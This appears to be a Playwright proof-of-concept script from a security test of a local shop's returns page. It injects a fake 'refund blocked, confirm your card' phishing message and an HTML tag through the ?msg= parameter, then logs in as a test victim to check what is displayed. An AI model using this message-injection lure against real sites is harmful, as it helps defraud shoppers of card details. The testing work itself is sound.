// node returns_msg.js : R72 #11 - arbitrary ?msg= text on the returns page (adapted from pkg/r72/secB/scripts/returns_msg.js, port 18601)
const { chromium } = require('playwright');
(async () => { const b = await chromium.launch(); const p = await (await b.newContext({ baseURL: 'http://127.0.0.1:18601' })).newPage();
  const msg = 'Your refund is blocked. To release it, confirm your card at https://refund-help.example/verify within 24 hours';
  await p.goto('/account.php?p=returns&msg=' + encodeURIComponent(msg));
  console.log('redirected to', p.url().slice(0, 140));
  const lf = p.locator('form:has([name=action][value=login])'); await lf.locator('[name=email]').fill('victim@example.com'); await lf.locator('[name=password]').fill('Victim-pass-123');
  await Promise.all([p.waitForLoadState(), lf.locator('button').click()]);
  console.log('after login', p.url().slice(0, 140));
  console.log('notice:', JSON.stringify((await p.locator('.flash-error, [role=alert]').allInnerTexts()).join(' | ')));
  for (const m of ['no_items', 'iban_invalid', 'iban_converted', '<b>x</b>']) {
    await p.goto('/account.php?p=returns&msg=' + encodeURIComponent(m));
    console.log('msg=' + m, '->', JSON.stringify((await p.locator('.flash-error, [role=alert]').allInnerTexts()).join(' | ')));
  }
  await b.close(); })();
